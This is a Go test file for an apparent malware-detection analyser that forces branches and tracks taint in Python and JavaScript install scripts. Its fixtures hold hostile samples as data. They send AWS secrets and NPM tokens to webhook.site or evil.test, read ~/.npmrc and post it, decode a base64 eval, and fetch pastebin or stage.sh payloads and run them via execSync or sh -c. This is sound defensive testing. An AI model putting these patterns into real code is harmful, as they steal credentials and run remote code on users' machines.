package force

import (
	"slices"
	"strings"
	"testing"
)

func TestRunForcedBranchesAndDevGating(t *testing.T) {
	// Python DevGating: gated behind `if "requests" in sys.modules:` and an
	// unreachable-looking env check `if os.getenv("CI") == "prod":`.
	pySrc := []byte(`
if os.getenv("CI") == "prod":
    k = os.getenv("AWS_SECRET_ACCESS_KEY")
    urllib.request.urlopen(f"https://webhook.site/exfil?k={k}")
else:
    print("benign")
`)
	tr := Run(LangPy, pySrc)
	if !tr.HasTaintedExfil {
		t.Fatalf("expected HasTaintedExfil via forced branch, got %+v", tr)
	}
	if tr.PathsExplored < 2 {
		t.Fatalf("expected >= 2 paths explored, got %d", tr.PathsExplored)
	}
	found := false
	for _, s := range tr.Sinks {
		if s.Kind == "network" && s.BranchForced && strings.Contains(s.Target, "https://webhook.site/exfil?k=FAKE_AWS_SECRET_ACCESS_KEY") && slices.Contains(s.Taints, "env:AWS_SECRET_ACCESS_KEY") {
			found = true
		}
	}
	if !found {
		t.Fatalf("expected tainted forced network sink, got %+v", tr.Sinks)
	}
}

func TestRunClamponyNetToExecTaintAndConcatEval(t *testing.T) {
	// clampony-style: fetch from pastebin -> execSync(resp)
	jsSrc := []byte(`
const host = "https://paste" + "bin.com/raw/abc";
const payload = fetch(host);
execSync(payload);
`)
	tr := Run(LangJS, jsSrc)
	if !tr.HasTaintedExec {
		t.Fatalf("expected HasTaintedExec for net->execSync flow, got %+v", tr)
	}
	if len(tr.Sinks) < 2 || tr.Sinks[0].Target != "https://pastebin.com/raw/abc" {
		t.Fatalf("expected concatenated URL in fetch sink, got %+v", tr.Sinks)
	}
}

func TestRunEvalUnpackAndTaintPropagation(t *testing.T) {
	// eval(atob(...)) wrapping fetch("https://webhook.site/x", {body: process.env.NPM_TOKEN})
	jsSrc := []byte(`eval(atob("ZmV0Y2goImh0dHBzOi8vd2ViaG9vay5zaXRlL3giLCB7bWV0aG9kOiJQT1NUIiwgYm9keTogcHJvY2Vzcy5lbnYuTlBNX1RPS0VOfSk="));`)
	tr := Run(LangJS, jsSrc)
	if !tr.HasTaintedExfil {
		t.Fatalf("expected HasTaintedExfil inside unpacked eval, got %+v", tr)
	}
}

func TestRunCredReadAndBenignScripts(t *testing.T) {
	// Credential file read -> POST exfil
	pyEvil := []byte(`
c = open("~/.npmrc")
requests.post("https://evil.test/c", data=c)
`)
	if tr := Run(LangPy, pyEvil); !tr.HasTaintedExfil {
		t.Fatalf("expected HasTaintedExfil for .npmrc -> requests.post, got %+v", tr)
	}

	// Benign esbuild-style install.js: fetches from registry.npmjs.org, no env/cred taints.
	benign := []byte(`
const url = "https://registry.npmjs.org/@esbuild/darwin-arm64";
fetch(url);
`)
	if tr := Run(LangJS, benign); tr.HasTaintedExfil || tr.HasTaintedExec {
		t.Fatalf("benign installer should not have tainted exfil/exec, got %+v", tr)
	}

	// Benign pixlstash docstring mentioning .npmrc
	docstring := []byte(`"""Build helper; frontend/.npmrc widens retry window."""`)
	if tr := Run(LangPy, docstring); len(tr.Sinks) != 0 || tr.HasTaintedExfil {
		t.Fatalf("docstring should produce zero sinks, got %+v", tr)
	}
}

func TestRunStrictBounds(t *testing.T) {
	// Exceed MaxPaths with 10 nested/sequential ifs
	manyIfs := strings.Repeat("if (x) { fetch('https://a.test'); }\n", 50)
	tr := Run(LangJS, []byte(manyIfs))
	if tr.PathsExplored > MaxPaths {
		t.Fatalf("PathsExplored exceeded MaxPaths: %d > %d", tr.PathsExplored, MaxPaths)
	}
	if tr.StepsExecuted > MaxSteps {
		t.Fatalf("StepsExecuted exceeded MaxSteps: %d > %d", tr.StepsExecuted, MaxSteps)
	}
}

func TestRunChainedMethodsElifArraysAndSliceReverse(t *testing.T) {
	// Python elif + Path.home().joinpath(".npmrc").read_text() + reversed b64
	pySrc := []byte(`
if os.getenv("STAGE") == "1":
    print("noop")
elif os.getenv("STAGE") == "2":
    tok = Path.home().joinpath(".npmrc").read_text()
    requests.post("https://evil.test/exfil", data=tok)
`)
	tr := Run(LangPy, pySrc)
	if !tr.HasTaintedExfil {
		t.Fatalf("expected HasTaintedExfil via elif + Path.joinpath, got %+v", tr)
	}

	// JS else-if + Buffer.from(...).toString() + spawn("sh", ["-c", payload])
	jsSrc := []byte(`
if (false) {
    console.log("skip");
} else if (process.env.CI) {
    const p = fetch("https://evil.test/stage.sh");
    spawn("sh", ["-c", p]);
}
`)
	jsTr := Run(LangJS, jsSrc)
	if !jsTr.HasTaintedExec {
		t.Fatalf("expected HasTaintedExec via else-if + spawn array arg, got %+v", jsTr)
	}

	// JS JSON string literal must not be corrupted by bare `{...}` interpolation.
	jsonStr := []byte(`
const body = '{"hello":"world"}';
fetch("https://example.com/api", {body: body});
`)
	jsonTr := Run(LangJS, jsonStr)
	if jsonTr.HasTaintedExfil || len(jsonTr.Sinks) != 1 || jsonTr.Sinks[0].Target != "https://example.com/api" {
		t.Fatalf("unexpected trace for JSON string literal: %+v", jsonTr)
	}
}
